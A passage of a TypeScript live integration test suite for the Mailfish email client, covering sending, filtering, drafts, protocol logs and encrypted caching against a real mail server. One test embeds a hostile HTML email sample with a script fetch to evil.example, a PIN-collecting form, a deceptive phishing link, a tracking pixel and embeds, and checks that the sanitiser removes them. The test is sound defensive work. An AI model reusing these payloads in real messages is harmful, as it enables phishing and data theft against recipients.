/*
 * Mailfish – tests against a real mail server. They log in to two mailboxes, write to each other
 * and tidy up afterwards. The mailboxes come from test/.accounts.json (never committed).
 *
 * Every message the tests create carries "[mailfish-test <run>]" in its subject and every folder
 * starts with "mailfish-test-"; cleanupLive() removes exactly those.
 *
 * Copyright (C) 2026 Jan-Maurice Dahlmanns (Bugfish) – GPL-3.0-only.
 */
import { randomBytes } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { ImapFlow } from 'imapflow';
import { condition, group as ruleGroup, newAccountInput } from '../src/shared/defaults';
import type { ComposeDraft, FolderInfo, ListRequest, MainEvent, MessageRow, OpenOptions, PublicAccount, SearchScope } from '../src/shared/types';
import { assert, equal, group, includes, makeEngine, rejects, root, sleep, test, viewDocument, waitFor, type Engine } from './harness';

interface LiveConfig {
  host: string;
  imapPort?: number;
  smtpPort?: number;
  accounts: { email: string; password: string; username?: string }[];
}

const RUN = randomBytes(4).toString('hex');
const PREFIX = `[mailfish-test ${RUN}]`;
const FOLDER = `mailfish-test-${RUN}`;
const MASTER = 'correct horse battery staple';
const OPEN: OpenOptions = { theme: { dark: false, bg: '#ffffff', text: '#111111', muted: '#666666', accent: '#0b6bcb', border: '#dddddd' }, darkReader: false, textSize: 14, collapseQuotes: true };

let engine: Engine;
let config: LiveConfig;
const accounts: PublicAccount[] = [];

function folderRequest(accountId: string, folder: string, query = '', scope: SearchScope = 'folder'): ListRequest {
  return { view: { kind: 'folder', accountId, folder }, query, scope, sort: 'date', ascending: false, conversations: false, offset: 0, limit: 200 };
}

async function folders(index: number): Promise<FolderInfo[]> {
  return engine.rpc('folders.list', accounts[index].id);
}

async function roleFolder(index: number, role: NonNullable<FolderInfo['role']>): Promise<string> {
  const found = (await folders(index)).find((f) => f.role === role);
  if (!found) throw new Error(`mailbox ${index + 1} has no ${role} folder`);
  return found.path;
}

async function rowsOf(index: number, folder: string, query = '', scope: SearchScope = 'folder'): Promise<MessageRow[]> {
  return (await engine.rpc('mail.list', folderRequest(accounts[index].id, folder, query, scope))).rows;
}

async function findMessage(index: number, folder: string, subject: string, timeoutMs = 60000): Promise<MessageRow> {
  let lastSync = 0;
  return waitFor(
    async () => {
      // IDLE normally reports new mail at once; asking again covers servers that are slow to announce it.
      if (Date.now() - lastSync > 4000) {
        lastSync = Date.now();
        void engine.rpc('folders.sync', accounts[index].id, folder).catch(() => undefined);
      }
      return (await rowsOf(index, folder)).find((row) => row.subject === subject);
    },
    `"${subject}" to arrive in ${folder} of mailbox ${index + 1}`,
    timeoutMs,
    250,
  );
}

async function send(from: number, to: number, subject: string, change: (draft: ComposeDraft) => void | Promise<void> = () => undefined): Promise<void> {
  const draft = await engine.rpc('compose.create', 'new', null, { accountId: accounts[from].id, to: accounts[to].email, subject, format: 'html' });
  draft.html = `<p>Test message “${subject}”.</p>`;
  await change(draft);
  const item = await engine.rpc('compose.send', draft);
  assert(item.state === 'waiting' || item.state === 'sending', 'the message is in the outbox');
}

/** A second, independent look at the mailbox: what the server itself says. */
async function onServer<T>(index: number, run: (client: ImapFlow) => Promise<T>): Promise<T> {
  const entry = config.accounts[index];
  const client = new ImapFlow({ host: config.host, port: config.imapPort ?? 993, secure: true, auth: { user: entry.username ?? entry.email, pass: entry.password }, logger: false });
  await client.connect();
  try {
    return await run(client);
  } finally {
    await client.logout().catch(() => undefined);
  }
}

async function serverMessage(index: number, folder: string, subject: string): Promise<{ uid: number; flags: string[] } | null> {
  return onServer(index, async (client) => {
    const lock = await client.getMailboxLock(folder);
    try {
      const found = await client.search({ header: { subject } }, { uid: true });
      if (!found || !found.length) return null;
      const message = await client.fetchOne(String(found[found.length - 1]), { flags: true, uid: true }, { uid: true });
      return message ? { uid: message.uid, flags: [...(message.flags ?? [])] } : null;
    } finally {
      lock.release();
    }
  });
}

async function filesBelow(dir: string): Promise<string[]> {
  const out: string[] = [];
  for (const entry of await fs.readdir(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) out.push(...(await filesBelow(full)));
    else out.push(full);
  }
  return out;
}

export async function registerLive(): Promise<void> {
  const file = path.join(root, 'test', '.accounts.json');
  if (!existsSync(file)) throw new Error('test/.accounts.json is missing: copy test/accounts.example.json and enter two test mailboxes.');
  config = JSON.parse(readFileSync(file, 'utf8')) as LiveConfig;
  if (!config.host || !Array.isArray(config.accounts) || config.accounts.length < 2) throw new Error('test/.accounts.json needs a host and two accounts.');

  group('Live mail server');

  test('a vault is created and both accounts connect', async () => {
    engine = await makeEngine('live');
    await engine.rpc('vault.create', MASTER, 'standard');
    await engine.rpc('settings.update', { compose: { undoSendSeconds: 0 }, general: { advancedMode: true } });
    for (const [index, entry] of config.accounts.slice(0, 2).entries()) {
      const input = newAccountInput();
      input.name = `Test ${index + 1}`;
      input.email = entry.email;
      input.imap = { host: config.host, port: config.imapPort ?? 993, security: 'tls', username: entry.username ?? entry.email, password: entry.password };
      input.smtp = { host: config.host, port: config.smtpPort ?? 465, security: 'tls', username: '', sameAsImap: true, noAuth: false };
      input.identities = [{ id: '', name: `Mailfish Test ${index + 1}`, email: entry.email, replyTo: '', organization: '', signatureId: null, autoBcc: '' }];
      const check = await engine.rpc('accounts.test', 'imap', { ...input.imap, password: entry.password });
      assert(check.ok, `IMAP test of ${input.name}: ${check.error}`);
      assert(check.tls && /^TLSv1\.[23]$/.test(check.tls.protocol), 'the connection is encrypted');
      const smtp = await engine.rpc('accounts.test', 'smtp', { host: config.host, port: config.smtpPort ?? 465, security: 'tls', username: entry.username ?? entry.email, password: entry.password });
      assert(smtp.ok, `SMTP test of ${input.name}: ${smtp.error}`);
      accounts.push(await engine.rpc('accounts.save', input));
    }
    await waitFor(async () => (await engine.rpc('accounts.status')).filter((s) => s.state === 'online').length === 2, 'both accounts to be online', 60000, 200);
    for (const [index, account] of accounts.entries()) {
      assert((await folders(index)).some((f) => f.role === 'inbox'), `${account.name} has an inbox`);
      for (const role of ['sent', 'drafts', 'trash', 'junk'] as const) await roleFolder(index, role);
    }
  });

  test('a wrong password is reported, not retried for ever', async () => {
    const entry = config.accounts[0];
    const check = await engine.rpc('accounts.test', 'imap', { host: config.host, port: config.imapPort ?? 993, security: 'tls', username: entry.username ?? entry.email, password: `${RUN}-not-the-password` });
    assert(!check.ok, 'the login is refused');
    assert(check.error.length > 0 && !check.error.includes(RUN), 'the error is readable and does not repeat the password');
  });

  test('a message travels from the first mailbox to the second', async () => {
    const subject = `${PREFIX} hello`;
    await send(0, 1, subject, (draft) => {
      draft.html = '<p>Hello from <b>Mailfish</b> – grüße, 你好. Keyword: zanzibar.</p>';
    });
    const row = await findMessage(1, 'INBOX', subject);
    equal(row.whoAddress, accounts[0].email, 'sender');
    assert(!row.seen, 'new mail is unread');
    const view = await engine.rpc('mail.open', row.ref, OPEN);
    const doc = await viewDocument(engine, view.url);
    equal(doc.status, 200, 'the prepared message is served');
    includes(doc.body, 'grüße, 你好', 'body text');
    includes(doc.csp, "default-src 'none'", 'content security policy');
    assert(!/script-src [^;]*('unsafe-inline'|\*|https?:)/.test(doc.csp), 'the policy allows no scripts');
    await engine.rpc('mail.closeView', view.token);
    equal((await viewDocument(engine, view.url)).status, 404, 'a closed view is gone');
    const sent = await findMessage(0, await roleFolder(0, 'sent'), subject);
    assert(sent.seen, 'the copy in Sent is marked as read');
  });

  test('the transmitted message reveals nothing about the computer', async () => {
    const row = (await rowsOf(1, 'INBOX')).find((r) => r.subject === `${PREFIX} hello`)!;
    const analysis = await engine.rpc('mail.analyse', row.ref);
    const names = analysis.headers.map((h) => h.name.toLowerCase());
    for (const leak of ['x-mailer', 'user-agent', 'x-originating-ip']) assert(!names.includes(leak), `no ${leak} header`);
    const messageId = analysis.headers.find((h) => h.name.toLowerCase() === 'message-id')?.value ?? '';
    assert(/^<[^@\s]+@[^@\s>]+>$/.test(messageId), 'a Message-ID is set');
    assert(!messageId.toLowerCase().includes(os.hostname().toLowerCase()), 'the Message-ID does not contain the name of the computer');
    assert(!analysis.source.toLowerCase().includes(os.hostname().toLowerCase()) || /^received:.*$/im.test(analysis.source), 'the name of the computer is not written into the message');
    assert(analysis.hops.length > 0, 'the route of the message is read from its Received lines');
  });

  test('replying sets the right recipient, subject and references', async () => {
    const original = (await rowsOf(1, 'INBOX')).find((r) => r.subject === `${PREFIX} hello`)!;
    const draft = await engine.rpc('compose.create', 'reply', original.ref, {});
    equal(draft.to.map((t) => t.address).join(','), accounts[0].email, 'the reply goes to the sender');
    equal(draft.subject, `Re: ${PREFIX} hello`, 'subject');
    assert(draft.inReplyTo.length > 0 && draft.references.length > 0, 'the reply refers to the original');
    includes(draft.html, 'zanzibar', 'the original is quoted');
    draft.html = `<p>Thank you!</p>${draft.html}`;
    await engine.rpc('compose.send', draft);
    const reply = await findMessage(0, 'INBOX', `Re: ${PREFIX} hello`);
    equal(reply.whoAddress, accounts[1].email, 'sender of the reply');
    await waitFor(async () => (await rowsOf(1, 'INBOX')).find((r) => r.id === original.id)?.answered, 'the original to be marked as answered');
    await waitFor(async () => (await serverMessage(1, 'INBOX', `${PREFIX} hello`))?.flags.includes('\\Answered'), 'the server to carry the \\Answered flag', 20000, 500);
  });

  test('attachments arrive intact and risky files are marked', async () => {
    const subject = `${PREFIX} attachments`;
    const text = `line one\nline two – ${RUN}\n`;
    const binary = randomBytes(40_000);
    await send(0, 1, subject, async (draft) => {
      draft.attachments.push(await engine.rpc('compose.attachData', draft.id, 'notes.txt', 'text/plain', Buffer.from(text).toString('base64'), false));
      draft.attachments.push(await engine.rpc('compose.attachData', draft.id, 'data.bin', 'application/octet-stream', binary.toString('base64'), false));
      draft.attachments.push(await engine.rpc('compose.attachData', draft.id, 'setup.exe', 'application/octet-stream', Buffer.from('MZ not a program').toString('base64'), false));
    });
    const row = await findMessage(1, 'INBOX', subject);
    equal(row.attachments, 3, 'the list shows three attachments');
    const view = await engine.rpc('mail.open', row.ref, OPEN);
    const named = (name: string) => view.attachments.find((a) => a.filename === name)!;
    equal(view.attachments.filter((a) => !a.inline).map((a) => a.filename).sort().join(','), 'data.bin,notes.txt,setup.exe', 'file names');
    assert(named('setup.exe').risky, 'the program file is marked as risky');
    assert(!named('notes.txt').risky, 'the text file is not');
    const target = path.join(engine.dir, 'saved-data.bin');
    engine.dialog.save = target;
    equal(await engine.rpc('mail.saveAttachment', row.ref, named('data.bin').id), target, 'saved where the user chose');
    assert((await fs.readFile(target)).equals(binary), 'the binary file is identical');
    await fs.rm(target);
    engine.dialog.save = null;
    const preview = await viewDocument(engine, `${view.url}preview/${named('notes.txt').id}`);
    includes(preview.body, `line two – ${RUN}`, 'the text file can be previewed inside the sandbox');
    await rejects(engine.rpc('mail.openAttachment', row.ref, named('setup.exe').id), '', 'a risky file is not opened');
    equal(engine.opened.length, 0, 'nothing was handed to Windows');
    await engine.rpc('mail.closeView', view.token);
  });

  test('flags and tags reach the server', async () => {
    const subject = `${PREFIX} attachments`;
    const row = (await rowsOf(1, 'INBOX')).find((r) => r.subject === subject)!;
    await engine.rpc('mail.setFlags', [row.ref], { seen: true, flagged: true, addKeywords: ['$label1'] });
    const local = (await rowsOf(1, 'INBOX')).find((r) => r.id === row.id)!;
    assert(local.seen && local.flagged && local.keywords.includes('$label1'), 'the list shows the change at once');
    const server = await waitFor(async () => {
      const m = await serverMessage(1, 'INBOX', subject);
      return m && m.flags.includes('\\Flagged') && m.flags.some((f) => f.toLowerCase() === '$label1') ? m : null;
    }, 'the flags to reach the server', 20000, 400);
    assert(server.flags.includes('\\Seen'), 'seen on the server');
    await engine.rpc('mail.setFlags', [row.ref], { flagged: false, removeKeywords: ['$label1'] });
    await waitFor(async () => {
      const m = await serverMessage(1, 'INBOX', subject);
      return m && !m.flags.includes('\\Flagged') && !m.flags.some((f) => f.toLowerCase() === '$label1');
    }, 'the flags to be removed on the server', 20000, 400);
  });

  test('searching finds messages locally and on the server', async () => {
    const inbox = (query: string, scope: SearchScope = 'folder') => rowsOf(1, 'INBOX', query, scope);
    const hello = `${PREFIX} hello`;
    const withFiles = await inbox(`subject:${RUN} has:attachment`);
    equal(withFiles.length, 1, 'has:attachment finds the one message with attachments');
    assert((await inbox(`from:${accounts[0].email} subject:${RUN}`)).some((r) => r.subject === hello), 'from: and subject:');
    const without = await inbox(`subject:${RUN} -subject:hello`);
    assert(without.length > 0 && !without.some((r) => r.subject === hello), 'a minus excludes');
    assert((await inbox('zanzibar')).some((r) => r.subject === hello), 'words of the text are found in the local copies');
    assert((await inbox(`subject:${RUN} is:unread`)).every((r) => !r.seen), 'is:unread');
    assert((await inbox(`subject:${RUN} hello`, 'all')).length >= 3, 'searching everywhere includes the other mailbox and its Sent folder');
    const broken = await engine.rpc('mail.list', folderRequest(accounts[1].id, 'INBOX', 'before:someday'));
    assert(broken.queryErrors.length > 0, 'a mistake in the search is explained instead of failing');
    const server = await engine.rpc('mail.searchServer', folderRequest(accounts[1].id, 'INBOX', 'zanzibar'));
    equal(server.error, '', 'the server search works');
    assert(server.found >= 1, 'the server finds the word as well');
  });

  test('folders can be created, renamed and filled', async () => {
    const id = accounts[1].id;
    await engine.rpc('folders.create', id, FOLDER);
    await waitFor(async () => (await folders(1)).some((f) => f.path === FOLDER), 'the new folder to appear');
    await engine.rpc('folders.rename', id, FOLDER, `${FOLDER}-moved`);
    await waitFor(async () => (await folders(1)).some((f) => f.path === `${FOLDER}-moved`) && !(await folders(1)).some((f) => f.path === FOLDER), 'the folder to be renamed');
    await engine.rpc('folders.rename', id, `${FOLDER}-moved`, FOLDER);
    await waitFor(async () => (await folders(1)).some((f) => f.path === FOLDER), 'the folder to have its name back');
    const subject = `${PREFIX} attachments`;
    const row = (await rowsOf(1, 'INBOX')).find((r) => r.subject === subject)!;
    await engine.rpc('mail.move', [row.ref], { folder: FOLDER });
    assert(!(await rowsOf(1, 'INBOX')).some((r) => r.subject === subject), 'the message leaves the list at once');
    await findMessage(1, FOLDER, subject);
    await waitFor(async () => (await serverMessage(1, FOLDER, subject)) && !(await serverMessage(1, 'INBOX', subject)), 'the server to have moved the message', 20000, 500);
    const moved = (await rowsOf(1, FOLDER)).find((r) => r.subject === subject)!;
    await engine.rpc('mail.copy', [moved.ref], 'INBOX');
    await findMessage(1, 'INBOX', subject);
    assert(await serverMessage(1, FOLDER, subject), 'copying keeps the original');
  });

  test('a folder can be put into another one, and rules follow it', async () => {
    const id = accounts[1].id;
    const delimiter = (await folders(1)).find((f) => f.path === FOLDER)?.delimiter ?? '/';
    await engine.rpc('folders.create', id, `${FOLDER}-outer`);
    await waitFor(async () => (await folders(1)).some((f) => f.path === `${FOLDER}-outer`), 'the outer folder');
    const rule = await engine.rpc('filters.save', { name: 'follows', enabled: true, accountIds: [id], root: ruleGroup('any', [condition('subject', 'contains', 'never-used-zanzibar')]), actions: [{ type: 'move', folder: FOLDER }], notes: '' });
    const target = async (): Promise<string> => {
      const action = (await engine.rpc('vault.data')).filters.find((f) => f.id === rule.id)?.actions[0];
      return action?.type === 'move' ? action.folder : '';
    };
    const nested = await engine.rpc('folders.rename', id, FOLDER, `${FOLDER}-outer${delimiter}${FOLDER}`);
    equal(nested, `${FOLDER}-outer${delimiter}${FOLDER}`, 'the new path');
    equal((await folders(1)).find((f) => f.path === nested)?.parent, `${FOLDER}-outer`, 'it lies in the other folder');
    equal(await target(), nested, 'the rule follows');
    assert((await rowsOf(1, nested)).length > 0 || (await findMessage(1, nested, `${PREFIX} attachments`)), 'with its messages');
    equal(await engine.rpc('folders.rename', id, nested, FOLDER), FOLDER, 'and back again');
    equal(await target(), FOLDER, 'the rule as well');
    await engine.rpc('filters.delete', rule.id);
  });

  test('a message moves to a folder of another account and keeps its flags, its tag and its date', async () => {
    const subject = `${PREFIX} attachments`;
    const remote = `${FOLDER}-other`;
    await engine.rpc('folders.create', accounts[0].id, remote);
    await waitFor(async () => (await folders(0)).some((f) => f.path === remote), 'the folder in the other account');
    const before = await findMessage(1, FOLDER, subject);
    await engine.rpc('mail.setFlags', [before.ref], { seen: true, flagged: true, addKeywords: ['$label2'] });
    await engine.rpc('mail.copy', [before.ref], remote, accounts[0].id);
    const copied = await findMessage(0, remote, subject);
    assert(await serverMessage(1, FOLDER, subject), 'a copy leaves the original alone');
    await engine.rpc('mail.delete', [copied.ref], true);
    await waitFor(async () => !(await serverMessage(0, remote, subject)), 'the copy to be gone', 20000, 500);
    await engine.rpc('mail.move', [(await findMessage(1, FOLDER, subject)).ref], { folder: remote, accountId: accounts[0].id });
    assert(!(await rowsOf(1, FOLDER)).some((r) => r.subject === subject), 'it leaves the first list at once');
    const after = await findMessage(0, remote, subject);
    equal(Math.floor(after.date / 1000), Math.floor(before.date / 1000), 'the date');
    assert(after.seen && after.flagged && after.keywords.includes('$label2'), `the marks (${JSON.stringify({ seen: after.seen, flagged: after.flagged, tags: after.keywords })})`);
    equal(after.attachments, before.attachments, 'the attachments');
    await waitFor(async () => (await serverMessage(0, remote, subject)) && !(await serverMessage(1, FOLDER, subject)), 'both servers to agree', 20000, 500);
    await rejects(engine.rpc('mail.move', [after.ref], { folder: 'mailfish-test-does-not-exist', accountId: accounts[1].id }), '', 'a folder that does not exist');
    assert(await serverMessage(0, remote, subject), 'then the message stays where it is');
  });

  test('a filter sorts and tags new mail the moment it arrives', async () => {
    const subject = `${PREFIX} filter-me`;
    const rule = await engine.rpc('filters.save', {
      name: `Live test ${RUN}`,
      enabled: true,
      accountIds: [],
      root: ruleGroup('all', [condition('subject', 'contains', `${RUN}] filter-me`), condition('from', 'contains', accounts[0].email)]),
      actions: [{ type: 'tag', keyword: '$label2' }, { type: 'flag' }, { type: 'move', folder: FOLDER }, { type: 'stop' }],
      notes: '',
    });
    await send(0, 1, subject);
    const row = await findMessage(1, FOLDER, subject);
    assert(row.flagged, 'the filter flagged it');
    assert(row.keywords.includes('$label2'), 'the filter tagged it');
    assert(!(await rowsOf(1, 'INBOX')).some((r) => r.subject === subject), 'it is not in the inbox');
    const trace = await engine.rpc('filters.test', row.ref, null);
    const mine = trace.rules.find((r) => r.ruleId === rule.id);
    assert(mine?.matched, 'the decision can be looked up afterwards');
    assert(mine!.conditions.every((c) => c.matched), 'every condition is shown as matched');
    const saved = (await engine.rpc('vault.data')).filters.find((f) => f.id === rule.id)!;
    assert(saved.matchCount >= 1, 'the rule counts its matches');
    await engine.rpc('filters.delete', rule.id);
  });

  test('hostile content is defused before it reaches the reader', async () => {
    const subject = `${PREFIX} hostile`;
    const html =
      '<html><body><p>Dear customer</p>' +
      '<script>document.title="pwned";fetch("https://evil.example/s")</script>' +
      '<img src="https://images.example/photo.jpg" width="300" height="200" alt="photo">' +
      '<img src="https://track.example/open.gif?id=1" width="1" height="1">' +
      '<a href="http://203.0.113.9/login" onclick="steal()">https://www.mybank.example/login</a>' +
      '<form action="https://evil.example/f"><input name="pin"></form>' +
      '<iframe src="https://evil.example/i"></iframe><object data="https://evil.example/o"></object>' +
      '<meta http-equiv="refresh" content="0;url=https://evil.example/r"></body></html>';
    const raw = [`From: "Some Sender" <sender@partner.example>`, `To: <${accounts[1].email}>`, `Subject: ${subject}`, `Date: ${new Date().toUTCString()}`, `Message-ID: <${RUN}.hostile@partner.example>`, 'MIME-Version: 1.0', 'Content-Type: text/html; charset=utf-8', '', html, ''].join('\r\n');
    await onServer(1, (client) => client.append('INBOX', Buffer.from(raw), [], new Date()));
    const junk = await roleFolder(1, 'junk');
    let lastSync = 0;
    const row = await waitFor(
      async () => {
        if (Date.now() - lastSync > 4000) {
          lastSync = Date.now();
          void engine.rpc('folders.sync', accounts[1].id, null).catch(() => undefined);
        }
        return [...(await rowsOf(1, 'INBOX')), ...(await rowsOf(1, junk))].find((r) => r.subject === subject);
      },
      'the hostile message to be listed',
      60000,
      300,
    );
    const view = await engine.rpc('mail.open', row.ref, OPEN);
    const doc = await viewDocument(engine, view.url);
    const body = doc.body.toLowerCase();
    for (const bad of ['<script', 'onclick', '<form', '<input', '<iframe', '<object', 'http-equiv', 'evil.example', 'steal()']) assert(!body.includes(bad), `the prepared document contains no "${bad}"`);
    assert(!/(src|srcset|action|background)\s*=\s*["']?\s*(https?:)?\/\//i.test(doc.body), 'nothing in the document loads from the internet');
    assert(view.removed.scripts >= 1 && view.removed.forms >= 1 && view.removed.embeds >= 2, 'what was removed is counted');
    equal(view.trackersBlocked, 1, 'the tracking pixel is blocked');
    equal(view.remoteImages, 1, 'one remote picture is offered for loading');
    assert(!view.imagesLoaded, 'remote pictures are not loaded on their own');
    assert(view.links.some((l) => l.mismatch), 'the lying link is recognised');
    includes(doc.csp, "default-src 'none'", 'policy');
    includes(doc.csp, "connect-src 'none'", 'the policy opens no connection');
    await engine.rpc('mail.closeView', view.token);
    const source = await engine.rpc('mail.open', row.ref, { ...OPEN, mode: 'source' });
    const sourceDoc = await viewDocument(engine, source.url);
    includes(sourceDoc.body, '&lt;script&gt;', 'the source view shows the script as text');
    assert(!sourceDoc.body.includes('<script>'), 'and never as a script');
    await engine.rpc('mail.closeView', source.token);
  });

  test('marking as junk moves the message, teaches the filter and can be undone', async () => {
    const subject = `${PREFIX} junk-me`;
    await send(0, 1, subject);
    const row = await findMessage(1, 'INBOX', subject);
    const before = await engine.rpc('filters.learningStats');
    const junk = await roleFolder(1, 'junk');
    await engine.rpc('mail.junk', [row.ref], true);
    const moved = await findMessage(1, junk, subject);
    assert((await engine.rpc('filters.learningStats')).spamMessages > before.spamMessages, 'the learning filter counted a junk message');
    await engine.rpc('mail.junk', [moved.ref], false);
    await findMessage(1, 'INBOX', subject);
    await waitFor(async () => !(await rowsOf(1, junk)).some((r) => r.subject === subject), 'the junk folder to be empty of it again');
    const after = await engine.rpc('filters.learningStats');
    assert(after.hamMessages > before.hamMessages, '"not junk" teaches the filter too');
  });

  test('drafts are saved on the server, can be continued and discarded', async () => {
    const subject = `${PREFIX} draft`;
    const drafts = await roleFolder(0, 'drafts');
    const draft = await engine.rpc('compose.create', 'new', null, { accountId: accounts[0].id, to: accounts[1].email, subject, format: 'html' });
    draft.html = '<p>Half a thought</p>';
    const ref = await engine.rpc('compose.saveDraft', draft);
    assert(ref && ref.folder === drafts, 'the draft is stored in the Drafts folder');
    draft.draftRef = ref;
    const listed = await findMessage(0, drafts, subject);
    assert(listed.draft, 'it carries the draft flag');
    draft.html = '<p>Half a thought, continued</p>';
    const second = await engine.rpc('compose.saveDraft', draft);
    assert(second, 'saving again works');
    draft.draftRef = second;
    await waitFor(
      async () => {
        void engine.rpc('folders.sync', accounts[0].id, drafts).catch(() => undefined);
        return (await rowsOf(0, drafts)).filter((r) => r.subject === subject).length === 1;
      },
      'the older copy of the draft to be replaced',
      30000,
      500,
    );
    const again = await engine.rpc('compose.create', 'edit', second, {});
    includes(again.html, 'continued', 'the draft opens with its latest text');
    equal(again.to[0]?.address, accounts[1].email, 'and its recipient');
    await engine.rpc('compose.discard', again.id, true);
    await engine.rpc('compose.discard', draft.id, true).catch(() => undefined);
    await waitFor(
      async () => {
        void engine.rpc('folders.sync', accounts[0].id, drafts).catch(() => undefined);
        return !(await rowsOf(0, drafts)).some((r) => r.subject === subject);
      },
      'the discarded draft to disappear',
      30000,
      500,
    );
    assert(!(await serverMessage(0, drafts, subject)), 'the server copy is gone too');
  });

  test('sending can be undone', async () => {
    const subject = `${PREFIX} undo`;
    await engine.rpc('settings.update', { compose: { undoSendSeconds: 20 } });
    try {
      const draft = await engine.rpc('compose.create', 'new', null, { accountId: accounts[0].id, to: accounts[1].email, subject, format: 'plain' });
      draft.text = 'Not yet.';
      const item = await engine.rpc('compose.send', draft);
      equal(item.state, 'waiting', 'the message waits in the outbox');
      assert(item.sendAt > Date.now() + 5000, 'it is sent later');
      const back = await engine.rpc('outbox.cancel', item.id);
      equal(back?.subject, subject, 'undo returns the message for editing');
      equal((await engine.rpc('outbox.list')).length, 0, 'the outbox is empty');
      if (back) await engine.rpc('compose.discard', back.id, true);
    } finally {
      await engine.rpc('settings.update', { compose: { undoSendSeconds: 0 } });
    }
    await sleep(2500);
    await engine.rpc('folders.sync', accounts[1].id, 'INBOX').catch(() => undefined);
    await sleep(1500);
    assert(!(await rowsOf(1, 'INBOX')).some((r) => r.subject === subject), 'the message was never sent');
    assert(!(await serverMessage(1, 'INBOX', subject)), 'the server has not seen it either');
  });

  test('addresses written to are offered as recipients', async () => {
    const suggestions = await engine.rpc('contacts.suggest', accounts[1].email.slice(0, 4), 10);
    assert(suggestions.some((s) => s.address.toLowerCase() === accounts[1].email.toLowerCase()), 'the collected address is suggested');
  });

  test('the server report tells what the server can do', async () => {
    const report = await engine.rpc('dev.report', accounts[0].id);
    equal(report.imap.error, '', 'IMAP part');
    equal(report.smtp.error, '', 'SMTP part');
    assert(report.imap.capabilities.length > 5, 'capabilities are listed');
    assert(report.imap.capabilities.some((c) => c.name.toUpperCase() === 'IDLE'), 'IDLE is recognised');
    assert(report.imap.capabilities.every((c) => c.description.length > 0), 'every recognised capability is explained');
    assert(report.imap.tls && /^TLSv1\.[23]$/.test(report.imap.tls.protocol), 'the encryption of the IMAP connection is shown');
    assert(report.smtp.tls && report.smtp.extensions.length > 0, 'SMTP extensions are listed');
    assert(report.imap.timings.login >= 0 && report.imap.folders > 0, 'timings and folders');
    assert(report.findings.length > 0, 'the report draws conclusions');
    const text = JSON.stringify(report);
    for (const entry of config.accounts.slice(0, 2)) {
      const user = entry.username ?? entry.email;
      assert(!text.includes(Buffer.from(`\u0000${user}\u0000${entry.password}`).toString('base64')), 'the report contains no login data');
    }
  });

  test('the protocol log never shows a password', async () => {
    const entries = await engine.rpc('dev.trace', 0);
    assert(entries.length > 20, 'the log has recorded the conversation');
    const all = entries.map((e) => e.text).join('\n');
    for (const entry of config.accounts.slice(0, 2)) {
      const user = entry.username ?? entry.email;
      assert(!all.includes(Buffer.from(`\u0000${user}\u0000${entry.password}`).toString('base64')), 'no AUTH PLAIN payload');
      const quoted = entry.password.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      assert(!new RegExp(`LOGIN\\s+\\S+\\s+"?${quoted}"?\\s*$`, 'im').test(all), 'no LOGIN password');
      assert(!new RegExp(`^${Buffer.from(entry.password).toString('base64').replace(/[+/=]/g, '\\$&')}$`, 'm').test(all), 'no AUTH LOGIN password');
    }
    assert(/hidden/i.test(all), 'the place of the password is visibly masked');
    assert(entries.some((e) => e.channel.startsWith('imap')) && entries.some((e) => e.channel.startsWith('smtp')), 'IMAP and SMTP are both recorded');
  });

  test('the raw console talks to the server directly', async () => {
    const id = `c-${RUN}`;
    const lines = (): string =>
      engine.events
        .filter((e): e is Extract<MainEvent, { type: 'console' }> => e.type === 'console' && e.consoleId === id && e.dir === 's')
        .map((e) => e.text)
        .join('\n');
    await engine.rpc('dev.console.open', id, { accountId: accounts[0].id, protocol: 'imap', login: false });
    await waitFor(() => /OK/i.test(lines()), 'the greeting of the server', 20000, 100);
    await engine.rpc('dev.console.send', id, 'x1 CAPABILITY');
    await waitFor(() => /x1 OK/i.test(lines()), 'the answer to CAPABILITY', 20000, 100);
    includes(lines(), 'IMAP4rev1', 'the capability line');
    await engine.rpc('dev.console.send', id, 'x2 NOOP');
    await waitFor(() => /x2 OK/i.test(lines()), 'the answer to NOOP', 20000, 100);
    await engine.rpc('dev.console.close', id);
  });

  test('locked, the data folder gives nothing away – and unlocking brings the mail back without the server', async () => {
    const before = await rowsOf(1, 'INBOX');
    assert(before.length >= 3, 'there is cached mail');
    const opened = before.find((r) => r.subject === `${PREFIX} hello`)!;
    await engine.rpc('mail.closeView', (await engine.rpc('mail.open', opened.ref, OPEN)).token);
    await engine.rpc('vault.lock');
    await rejects(engine.rpc('mail.list', folderRequest(accounts[1].id, 'INBOX')), 'LOCKED', 'the list is refused while locked');
    await rejects(engine.rpc('vault.data'), 'LOCKED', 'so are the accounts');
    await rejects(engine.rpc('dev.trace', 0), 'LOCKED', 'and the protocol log');

    const needles = [RUN, 'mailfish-test', 'zanzibar', 'Half a thought', 'Mailfish Test', ...config.accounts.slice(0, 2).map((a) => a.email), config.host];
    const secrets = config.accounts.slice(0, 2).map((a) => a.password).filter((p) => p.length >= 4);
    let bytes = 0;
    let files = 0;
    for (const file of await filesBelow(engine.dir)) {
      const content = await fs.readFile(file);
      bytes += content.length;
      files += 1;
      const name = path.relative(engine.dir, file);
      for (const needle of needles) {
        assert(!content.includes(Buffer.from(needle, 'utf8')) && !content.includes(Buffer.from(needle, 'utf16le')), `"${needle}" is readable in ${name}`);
        assert(!name.toLowerCase().includes(needle.toLowerCase()), `the file name ${name} gives away "${needle}"`);
      }
      for (const secret of secrets) assert(!content.includes(Buffer.from(secret, 'utf8')), `a mailbox password is readable in ${name}`);
      assert(!/inbox|sent|draft|junk|trash/i.test(name), `the file name ${name} names a folder`);
    }
    assert(files > 5 && bytes > 50_000, 'the encrypted copies are on disk');

    equal((await engine.rpc('vault.unlock', 'not the master password')).ok, false, 'a wrong master password is refused');
    equal((await engine.rpc('vault.unlock', MASTER)).ok, true, 'the right one opens the vault');
    const cached = await rowsOf(1, 'INBOX');
    assert(cached.some((r) => r.subject === `${PREFIX} hello`), 'the list is there at once, from the encrypted copies');
    const view = await engine.rpc('mail.open', cached.find((r) => r.subject === `${PREFIX} hello`)!.ref, OPEN);
    includes((await viewDocument(engine, view.url)).body, 'zanzibar', 'so is the text of a message that was read before');
    await engine.rpc('mail.closeView', view.token);
    await waitFor(async () => (await engine.rpc('accounts.status')).filter((s) => s.state === 'online').length === 2, 'both accounts to be online again', 60000, 200);
  });

  test('the key of the cached mail can be replaced', async () => {
    const statsBefore = await engine.rpc('storage.cacheStats');
